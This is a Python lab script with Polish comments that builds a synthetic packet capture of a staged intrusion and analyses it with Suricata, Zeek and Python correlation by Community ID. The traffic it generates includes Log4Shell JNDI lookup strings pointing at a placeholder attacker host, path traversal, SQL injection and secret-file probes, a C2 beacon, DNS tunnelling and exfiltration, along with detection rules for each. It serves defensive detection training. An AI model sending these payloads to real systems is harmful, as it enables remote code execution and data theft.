"""Lab 26/05: rdzeń otwartoźródłowego SOC (jak w Security Onion) — Suricata + Zeek na tym samym ruchu, korelacja po Community ID.

1) Ruch: deterministyczny pcap (scapy, ziarno 2605) — sieć sklepu JavaQuest 10.20.0.0/24: zwykłe HTTP i DNS, skan portów
   z 203.0.113.50, próby ataków WWW (trawersal, .env, Log4Shell w nagłówku), połączenie zwrotne app-01 → 203.0.113.50:1389,
   beacon HTTP co ~60 s do 198.51.100.77:8080, tunel DNS (TXT, długie subdomeny), eksfiltracja ~5 MB przez TLS z SNI.
2) Suricata 8.0.8 (jasonish/suricata): reguły ET Open (suricata-update) + własne local.rules, eve.json z community_id.
3) Zeek 9.0.2 (zeek/zeek): conn/http/dns/ssl/notice w JSON z community_id.
4) Python: korelacja alert → przepływ → log protokołu, oś czasu incydentu, statystyki beaconu, tunelu DNS, skanu i eksfiltracji.
Uruchom (po source env.sh): python -I ns26_05_soc_lab.py [--json] [--keep-image]
"""
import collections
import json
import math
import os
import random
import shutil
import statistics
import subprocess
import sys
import time
from datetime import datetime, timezone

sys.stdout.reconfigure(encoding="utf-8")
HERE = os.path.dirname(os.path.abspath(__file__))
SUR_IMG, ZEEK_IMG = "jasonish/suricata:8.0.8", "zeek/zeek:9.0.2"
SCAPY = "2.8.0"
T0 = datetime(2026, 12, 8, 1, 0, tzinfo=timezone.utc).timestamp()
WEB, APP, WS, RES, ATT, C2 = "10.20.0.80", "10.20.0.21", "10.20.0.11", "10.20.0.53", "203.0.113.50", "198.51.100.77"
MAC = {"a": "02:00:00:00:00:01", "b": "02:00:00:00:00:02"}


def sh(*a, t=1800):
    r = subprocess.run(list(a), capture_output=True, timeout=t)
    return r.returncode, r.stdout.decode("utf-8", "replace"), r.stderr.decode("utf-8", "replace")


# ---------------- generowanie ruchu ----------------
def build_pcap(path):
    from scapy.all import DNS, DNSQR, DNSRR, IP, TCP, UDP, Ether, Raw, wrpcap
    R = random.Random(2605)
    pk = []

    def add(p, t):
        p.time = t
        pk.append(p)

    def ip(s, d):
        return Ether(src=MAC["a"], dst=MAC["b"]) / IP(src=s, dst=d, ttl=64)

    def tcp(c, s, sport, dport, t, c2s=(), s2c=(), mss=1400):
        """Pełna sesja: uzgodnienie, dane klienta, dane serwera, zamknięcie FIN. Zwraca czas końca."""
        cs, ss = R.randint(1, 2 ** 31), R.randint(1, 2 ** 31)
        add(ip(c, s) / TCP(sport=sport, dport=dport, flags="S", seq=cs), t)
        add(ip(s, c) / TCP(sport=dport, dport=sport, flags="SA", seq=ss, ack=cs + 1), t + 0.001)
        add(ip(c, s) / TCP(sport=sport, dport=dport, flags="A", seq=cs + 1, ack=ss + 1), t + 0.002)
        cs, ss, t = cs + 1, ss + 1, t + 0.003
        for direction, chunks in (("c", c2s), ("s", s2c)):
            for data in chunks:
                for i in range(0, len(data), mss):
                    seg = data[i:i + mss]
                    if direction == "c":
                        add(ip(c, s) / TCP(sport=sport, dport=dport, flags="PA", seq=cs, ack=ss) / Raw(seg), t)
                        cs += len(seg)
                        if (i // mss) % 8 == 7 or i + mss >= len(data):
                            add(ip(s, c) / TCP(sport=dport, dport=sport, flags="A", seq=ss, ack=cs), t + 0.0005)
                    else:
                        add(ip(s, c) / TCP(sport=dport, dport=sport, flags="PA", seq=ss, ack=cs) / Raw(seg), t)
                        ss += len(seg)
                        if (i // mss) % 8 == 7 or i + mss >= len(data):
                            add(ip(c, s) / TCP(sport=sport, dport=dport, flags="A", seq=cs, ack=ss), t + 0.0005)
                    t += 0.001
        add(ip(c, s) / TCP(sport=sport, dport=dport, flags="FA", seq=cs, ack=ss), t + 0.01)
        add(ip(s, c) / TCP(sport=dport, dport=sport, flags="FA", seq=ss, ack=cs + 1), t + 0.011)
        add(ip(c, s) / TCP(sport=sport, dport=dport, flags="A", seq=cs + 1, ack=ss + 1), t + 0.012)
        return t + 0.012

    def http_req(method, uri, host, ua, body=b"", extra=""):
        h = f"{method} {uri} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {ua}\r\nAccept: */*\r\n{extra}"
        if body:
            h += f"Content-Type: application/json\r\nContent-Length: {len(body)}\r\n"
        return (h + "\r\n").encode() + body

    def http_resp(code, reason, body):
        return f"HTTP/1.1 {code} {reason}\r\nServer: nginx\r\nContent-Type: application/json\r\nContent-Length: {len(body)}\r\n\r\n".encode() + body

    def dns(c, t, name, qtype="A", ans="93.184.216.34", sport=None):
        sport = sport or R.randint(20000, 60000)
        qid = R.randint(1, 65535)
        add(ip(c, RES) / UDP(sport=sport, dport=53) / DNS(id=qid, rd=1, qd=DNSQR(qname=name, qtype=qtype)), t)
        rr = DNSRR(rrname=name, type="TXT", rdata=[ans.encode()], ttl=30) if qtype == "TXT" else DNSRR(rrname=name, type="A", rdata=ans, ttl=300)
        add(ip(RES, c) / UDP(sport=53, dport=sport) / DNS(id=qid, qr=1, aa=0, rd=1, ra=1, qd=DNSQR(qname=name, qtype=qtype), an=rr), t + 0.02)

    # 1) zwykły ruch: pracownik i aplikacja (cały okres 01:00–02:30)
    sciezki = ["/", "/api/produkty", "/api/koszyk", "/api/zamowienia", "/static/app.js"]
    for i in range(60):
        t = T0 + R.uniform(0, 5400)
        p = R.choice(sciezki)
        tcp(WS, WEB, R.randint(40000, 60000), 80, t, [http_req("GET", p, "sklep.javaquest.lab", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Firefox/140.0")],
            [http_resp(200, "OK", b'{"ok":true,"n":' + str(R.randint(1, 99)).encode() + b'}')])
    for i in range(40):
        dns(R.choice([WS, APP]), T0 + R.uniform(0, 5400), R.choice(["api.firma.pl.", "repo.maven.apache.org.", "github.com.", "login.microsoftonline.com."]))
    # 2) skan portów 01:02 z 203.0.113.50 (SYN; otwarte 80/443 → SYN-ACK + RST, zamknięte → RST-ACK)
    porty = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 1433, 1521, 2375, 3306, 3389, 5432, 5900, 6379, 8000, 8080, 8443, 9000, 9200, 11211, 27017, 6443, 10250, 5000]
    for i, port in enumerate(porty):
        t, sp, sq = T0 + 120 + i * 0.05, 45000 + i, R.randint(1, 2 ** 31)
        add(ip(ATT, WEB) / TCP(sport=sp, dport=port, flags="S", seq=sq), t)
        if port in (80, 443):
            add(ip(WEB, ATT) / TCP(sport=port, dport=sp, flags="SA", seq=R.randint(1, 2 ** 31), ack=sq + 1), t + 0.001)
            add(ip(ATT, WEB) / TCP(sport=sp, dport=port, flags="R", seq=sq + 1), t + 0.002)
        else:
            add(ip(WEB, ATT) / TCP(sport=port, dport=sp, flags="RA", seq=0, ack=sq + 1), t + 0.001)
    # 3) ataki WWW 01:05
    ua_skan = "Mozilla/5.0 zgrab/0.x"
    t = T0 + 300
    for uri, code, reason in [("/.env", 404, "Not Found"), ("/.git/config", 404, "Not Found"), ("/actuator/env", 404, "Not Found"),
                              ("/static/../../../etc/passwd", 400, "Bad Request"), ("/api/produkty?id=1%27%20OR%20%271%27=%271", 400, "Bad Request")]:
        t = tcp(ATT, WEB, R.randint(40000, 60000), 80, t + 2, [http_req("GET", uri, "sklep.javaquest.lab", ua_skan)], [http_resp(code, reason, b'{"blad":true}')])
    t_log4 = T0 + 330
    tcp(ATT, WEB, 51515, 80, t_log4, [http_req("GET", "/api/produkty", "sklep.javaquest.lab", "${jndi:ldap://203.0.113.50:1389/a}",
                                                extra="X-Api-Version: ${jndi:ldap://203.0.113.50:1389/a}\r\n")], [http_resp(200, "OK", b'{"ok":true}')])
    # 4) połączenie zwrotne app-01 → 203.0.113.50:1389 (LDAP) 4 s później i pobranie klasy przez HTTP
    tcp(APP, ATT, 38211, 1389, t_log4 + 4, [b"\x30\x0c\x02\x01\x01\x60\x07\x02\x01\x03\x04\x00\x80\x00"], [b"\x30\x0c\x02\x01\x01\x61\x07\x0a\x01\x00\x04\x00\x04\x00"])
    tcp(APP, ATT, 38212, 8000, t_log4 + 5, [http_req("GET", "/Exploit.class", "203.0.113.50:8000", "Java/25.0.1")],
        [http_resp(200, "OK", b"\xca\xfe\xba\xbe" + bytes(R.randint(0, 255) for _ in range(1800)))])
    # 5) beacon co ~60 s do C2 (01:10–02:10)
    beacon_t = []
    for i in range(60):
        tb = T0 + 600 + i * 60 + R.uniform(-1.5, 1.5)
        beacon_t.append(tb)
        tcp(APP, C2, R.randint(40000, 60000), 8080, tb, [http_req("POST", "/api/v1/ping", "198.51.100.77:8080", "Go-http-client/1.1", body=b'{"id":"a1f3","s":"ok"}')],
            [http_resp(200, "OK", b'{"cmd":"sleep"}')])
    # 6) tunel DNS 01:20 — 40 zapytań TXT z długimi subdomenami
    alf = "abcdefghijklmnopqrstuvwxyz234567"
    for i in range(40):
        sub = "".join(R.choice(alf) for _ in range(52))
        dns(APP, T0 + 1200 + i * 3, f"{sub}.{i:03d}.t.zly-tunel.example.", qtype="TXT", ans="ok")
    # 7) eksfiltracja 02:15 przez TLS (ClientHello z SNI, ServerHello, ~5 MB rekordów application data)
    def u16(n):
        return n.to_bytes(2, "big")

    def record(hs_type, body, ver=b"\x03\x01"):  # rekord handshake: typ 22, nagłówek handshake 4 B
        hs = bytes([hs_type]) + len(body).to_bytes(3, "big") + body
        return b"\x16" + ver + u16(len(hs)) + hs
    sni = b"cdn-aktualizacje.example"
    ext_sni = u16(0) + u16(len(sni) + 5) + u16(len(sni) + 3) + b"\x00" + u16(len(sni)) + sni
    ext_grp = u16(10) + u16(6) + u16(4) + u16(29) + u16(23)
    exts = ext_sni + ext_grp
    suites = [0xc02f, 0xc030, 0x1301]
    ch_body = b"\x03\x03" + bytes(R.randint(0, 255) for _ in range(32)) + b"\x00" + u16(2 * len(suites)) + b"".join(u16(x) for x in suites) + b"\x01\x00" + u16(len(exts)) + exts
    ch = record(1, ch_body)
    shello = record(2, b"\x03\x03" + bytes(R.randint(0, 255) for _ in range(32)) + b"\x00" + u16(0xc02f) + b"\x00", ver=b"\x03\x03") + b"\x14\x03\x03\x00\x01\x01"
    blob = bytearray()
    for _ in range(330):
        rec = bytes(R.randint(0, 255) for _ in range(16000))
        blob += b"\x17\x03\x03" + len(rec).to_bytes(2, "big") + rec
    tcp(APP, C2, 49733, 443, T0 + 4500, [bytes(ch), bytes(blob)], [bytes(shello), b"\x17\x03\x03\x00\x20" + bytes(32)])
    pk.sort(key=lambda p: p.time)
    wrpcap(path, pk)
    return {"pakietow": len(pk), "beacon_czasy": beacon_t}


LOCAL_RULES = r"""alert http any any -> $HOME_NET any (msg:"LAB Log4Shell: ${jndi: w naglowkach HTTP"; flow:established,to_server; http.header; content:"${jndi:"; nocase; classtype:attempted-admin; sid:1000001; rev:1;)
alert http any any -> $HOME_NET any (msg:"LAB Trawersal sciezki ../ w URI"; flow:established,to_server; http.uri.raw; content:"../"; classtype:web-application-attack; sid:1000002; rev:1;)
alert tcp $HOME_NET any -> $EXTERNAL_NET 1389 (msg:"LAB Polaczenie wychodzace na port LDAP 1389 (callback JNDI)"; flow:to_server; flags:S; classtype:trojan-activity; sid:1000003; rev:1;)
alert dns $HOME_NET any -> any any (msg:"LAB Dlugie etykiety DNS (mozliwy tunel)"; dns.query; pcre:"/^[a-z2-7]{40,}\./"; threshold:type limit, track by_src, count 1, seconds 3600; classtype:policy-violation; sid:1000004; rev:1;)
alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"LAB Go-http-client do adresu zewnetrznego (beacon?)"; flow:established,to_server; http.user_agent; content:"Go-http-client"; threshold:type limit, track by_src, count 1, seconds 3600; classtype:trojan-activity; sid:1000005; rev:1;)
alert tls $HOME_NET any -> $EXTERNAL_NET any (msg:"LAB SNI z listy IOC (cdn-aktualizacje.example)"; tls.sni; content:"cdn-aktualizacje.example"; classtype:trojan-activity; sid:1000006; rev:1;)
alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"LAB Java pobiera plik .class z adresu zewnetrznego"; flow:established,to_server; http.user_agent; content:"Java/"; http.uri; content:".class"; endswith; classtype:trojan-activity; sid:1000007; rev:1;)
"""


def readj(path):
    out = []
    if os.path.exists(path):
        with open(path, encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if line.startswith("{"):
                    out.append(json.loads(line))
    return out


def iso(ts):
    return datetime.fromtimestamp(float(ts), tz=timezone.utc).strftime("%H:%M:%S")


def main():
    keep = "--keep-image" in sys.argv
    had = set(sh("docker", "images", "--format", "{{.Repository}}:{{.Tag}}")[1].split())
    work = os.path.join(os.environ.get("LAB_TMP") or os.path.join(HERE, "target", "tmp"), "ns2605_work")
    shutil.rmtree(work, ignore_errors=True)
    for d in ["py", "pcap", "sur", "zeek", "rules"]:
        os.makedirs(os.path.join(work, d))
    out = {"wersje": {"suricata_obraz": SUR_IMG, "zeek_obraz": ZEEK_IMG, "scapy": SCAPY}}
    try:
        r = subprocess.run([sys.executable, "-m", "pip", "install", "-q", "--disable-pip-version-check", "--target", os.path.join(work, "py"), f"scapy=={SCAPY}"],
                           capture_output=True, timeout=900)
        if r.returncode:
            raise RuntimeError("pip: " + r.stderr.decode()[-800:])
        sys.path.insert(0, os.path.join(work, "py"))
        g = build_pcap(os.path.join(work, "pcap", "lab.pcap"))
        out["pcap"] = {"pakietow": g["pakietow"], "bajtow": os.path.getsize(os.path.join(work, "pcap", "lab.pcap"))}
        with open(os.path.join(work, "rules", "local.rules"), "w", encoding="utf-8", newline="\n") as f:
            f.write(LOCAL_RULES)
        mnt = ["-v", os.path.join(work, "pcap") + ":/pcap:ro", "-v", os.path.join(work, "rules") + ":/lab-rules"]
        # ---- Suricata: ET Open + local.rules ----
        t0 = time.time()
        sur_cmd = ("suricata-update --no-test --no-reload -o /lab-rules/et >/lab-rules/update.log 2>&1; "
                   "suricata -V | head -1 > /out/wersja.txt; "
                   "cat /lab-rules/et/suricata.rules /lab-rules/local.rules > /lab-rules/all.rules; "
                   "suricata -k none -r /pcap/lab.pcap -l /out -S /lab-rules/all.rules "
                   "--set outputs.1.eve-log.community-id=true --set stats.enabled=yes > /out/run.log 2>&1; echo rc=$? >> /out/run.log")
        code, o, e = sh("docker", "run", "--rm", "--memory", "1g", *mnt, "-v", os.path.join(work, "sur") + ":/out", "--entrypoint", "sh", SUR_IMG, "-c", sur_cmd)
        out["suricata_s"] = round(time.time() - t0)
        out["suricata_wersja"] = open(os.path.join(work, "sur", "wersja.txt"), encoding="utf-8").read().strip()
        etn = 0
        etf = os.path.join(work, "rules", "et", "suricata.rules")
        if os.path.exists(etf):
            with open(etf, encoding="utf-8", errors="replace") as f:
                etn = sum(1 for line in f if line.startswith("alert") or line.startswith("drop"))
        out["reguly_et_aktywne"] = etn
        out["suricata_run_ogon"] = open(os.path.join(work, "sur", "run.log"), encoding="utf-8", errors="replace").read()[-600:]
        eve = readj(os.path.join(work, "sur", "eve.json"))
        out["eve_typy"] = dict(collections.Counter(e["event_type"] for e in eve).most_common())
        alerts = [e for e in eve if e["event_type"] == "alert"]
        # ---- Zeek ----
        t0 = time.time()
        zeek_cmd = ("cd /out && zeek --version > wersja.txt && zeek -C -r /pcap/lab.pcap LogAscii::use_json=T "
                    "policy/protocols/conn/community-id-logging policy/frameworks/notice/community-id > run.log 2>&1; echo rc=$? >> run.log")
        code, o, e = sh("docker", "run", "--rm", "--memory", "1g", *mnt, "-v", os.path.join(work, "zeek") + ":/out", "--entrypoint", "sh", ZEEK_IMG, "-c", zeek_cmd)
        out["zeek_s"] = round(time.time() - t0)
        out["zeek_wersja"] = open(os.path.join(work, "zeek", "wersja.txt"), encoding="utf-8").read().strip()
        out["zeek_run_ogon"] = open(os.path.join(work, "zeek", "run.log"), encoding="utf-8", errors="replace").read()[-400:]
        Z = {}
        for fn in sorted(os.listdir(os.path.join(work, "zeek"))):
            if fn.endswith(".log") and fn != "run.log":
                Z[fn[:-4]] = readj(os.path.join(work, "zeek", fn))
        out["zeek_logi"] = {k: len(v) for k, v in Z.items()}
        conn = Z.get("conn", [])
        by_cid = {c.get("community_id"): c for c in conn}
        by_uid = collections.defaultdict(dict)
        for log in ["http", "dns", "ssl", "files"]:
            for rec in Z.get(log, []):
                uids = [rec["uid"]] if "uid" in rec else rec.get("conn_uids", [])
                for u in uids:
                    by_uid[u].setdefault(log, []).append(rec)
        # ---- analiza alertów ----
        sig = collections.Counter((a["alert"]["signature_id"], a["alert"]["signature"], a["alert"].get("severity")) for a in alerts)
        out["alerty"] = len(alerts)
        out["sygnatury"] = [[s[0], s[1], s[2], n] for s, n in sorted(sig.items(), key=lambda x: (-x[1], x[0][0]))]
        out["alerty_et"] = sum(1 for a in alerts if a["alert"]["signature_id"] < 1000000 or a["alert"]["signature_id"] >= 2000000)
        out["alerty_lab"] = sum(1 for a in alerts if 1000000 <= a["alert"]["signature_id"] < 1100000)
        korel, ok = [], 0
        for a in alerts:
            c = by_cid.get(a.get("community_id"))
            if c:
                ok += 1
            korel.append({"czas": iso(datetime.fromisoformat(a["timestamp"].replace("+0000", "+00:00")).timestamp()), "sid": a["alert"]["signature_id"],
                          "sygnatura": a["alert"]["signature"][:80], "src": f'{a["src_ip"]}:{a.get("src_port", "")}', "dst": f'{a["dest_ip"]}:{a.get("dest_port", "")}',
                          "community_id": a.get("community_id"), "zeek_uid": c["uid"] if c else None, "zeek_stan": c.get("conn_state") if c else None,
                          "zeek_bajty": (c.get("orig_bytes", 0) or 0, c.get("resp_bytes", 0) or 0) if c else None,
                          "zeek_protokol": sorted(by_uid[c["uid"]].keys()) if c else []})
        out["alerty_z_przeplywem_zeek"] = ok
        grp = collections.defaultdict(lambda: {"n": 0, "sid": set(), "t": []})
        for a in alerts:
            key = " ↔ ".join(sorted([a["src_ip"], a["dest_ip"]]))
            grp[key]["n"] += 1
            grp[key]["sid"].add(a["alert"]["signature_id"])
            grp[key]["t"].append(a["timestamp"][11:19])
        out["grupy"] = sorted([[k, v["n"], len(v["sid"]), min(v["t"]), max(v["t"])] for k, v in grp.items()], key=lambda x: x[3])
        out["unikalnych_sygnatur"] = len(sig)
        out["stream_alerty"] = [[a["alert"]["signature"], f'{a["src_ip"]}:{a.get("src_port")}', f'{a["dest_ip"]}:{a.get("dest_port")}'] for a in alerts
                                if a["alert"]["signature"].startswith("SURICATA STREAM")]
        out["korelacja"] = sorted(korel, key=lambda k: k["czas"])[:40]
        cid_przyklad = next((k for k in korel if k["sid"] == 1000001 and k["zeek_uid"]), None)
        if cid_przyklad:
            h = by_uid[cid_przyklad["zeek_uid"]].get("http", [{}])[0]
            out["przyklad_pivot"] = {"alert": cid_przyklad, "zeek_http": {k: h.get(k) for k in ["method", "host", "uri", "user_agent", "status_code", "response_body_len"]}}
        # ---- polowanie na danych Zeek ----
        zew = [c for c in conn if c["id.orig_h"].startswith("10.20.") and not c["id.resp_h"].startswith("10.20.")]
        bc = sorted(c["ts"] for c in conn if c["id.resp_h"] == C2 and c["id.resp_p"] == 8080)
        d = [b - a for a, b in zip(bc, bc[1:])]
        out["beacon"] = {"polaczen": len(bc), "srednia_s": round(statistics.mean(d), 2), "odch_std_s": round(statistics.pstdev(d), 2),
                         "min_s": round(min(d), 2), "maks_s": round(max(d), 2), "od": iso(bc[0]), "do": iso(bc[-1])}
        dq = [r for r in Z.get("dns", []) if r.get("query")]

        def ent(s):
            cnt = collections.Counter(s)
            return -sum(v / len(s) * math.log2(v / len(s)) for v in cnt.values())
        dl = collections.defaultdict(lambda: {"n": 0, "maks_dl": 0, "ent": []})
        for r in dq:
            q = r["query"]
            parts = q.split(".")
            base = ".".join(parts[-2:])
            x = dl[base]
            x["n"] += 1
            x["maks_dl"] = max(x["maks_dl"], len(q))
            x["ent"].append(ent(parts[0]))
        out["dns_domeny"] = sorted([[k, v["n"], v["maks_dl"], round(statistics.mean(v["ent"]), 2)] for k, v in dl.items()], key=lambda x: -x[1])
        sk = collections.defaultdict(lambda: {"porty": set(), "stany": collections.Counter()})
        for c in conn:
            sk[c["id.orig_h"]]["porty"].add(c["id.resp_p"])
            sk[c["id.orig_h"]]["stany"][c.get("conn_state")] += 1
        out["skan"] = {h: {"porty": len(v["porty"]), "stany": dict(v["stany"])} for h, v in sk.items() if len(v["porty"]) >= 10}
        top = sorted(zew, key=lambda c: -(c.get("orig_bytes") or 0))[:3]
        out["najwiecej_wyslane"] = [{"uid": c["uid"], "dst": f'{c["id.resp_h"]}:{c["id.resp_p"]}', "orig_bytes": c.get("orig_bytes"), "resp_bytes": c.get("resp_bytes"),
                                     "czas_s": round(c.get("duration") or 0, 2), "usluga": c.get("service"),
                                     "sni": (by_uid[c["uid"]].get("ssl") or [{}])[0].get("server_name")} for c in top]
        out["zeek_notice"] = [n.get("note") for n in Z.get("notice", [])]
        out["zeek_weird"] = dict(collections.Counter(w.get("name") for w in Z.get("weird", [])).most_common(8))
        out["zeek_http_zew"] = [[h.get("host"), h.get("uri"), h.get("user_agent"), h.get("status_code")] for h in Z.get("http", [])
                                if not str(h.get("id.resp_h", "")).startswith("10.20.")][:3]
        ldap = [c for c in conn if c["id.resp_p"] == 1389]
        out["callback_ldap"] = [{"ts": iso(c["ts"]), "src": c["id.orig_h"], "dst": c["id.resp_h"], "stan": c.get("conn_state")} for c in ldap]
        out["przyklad_conn"] = {k: v for k, v in (ldap[0] if ldap else {}).items() if k not in ("local_orig", "local_resp")}
        out["przyklad_eve"] = next(({k: a[k] for k in ["timestamp", "event_type", "src_ip", "src_port", "dest_ip", "dest_port", "proto", "community_id", "alert", "http"] if k in a}
                                    for a in alerts if a["alert"]["signature_id"] == 1000001), None)
    finally:
        if not keep:
            for img in [SUR_IMG, ZEEK_IMG]:
                if img not in had:
                    sh("docker", "rmi", "-f", img)
        shutil.rmtree(work, ignore_errors=True)
    print(json.dumps(out, ensure_ascii=False, indent=None if "--json" in sys.argv else 1, default=str))


if __name__ == "__main__":
    main()
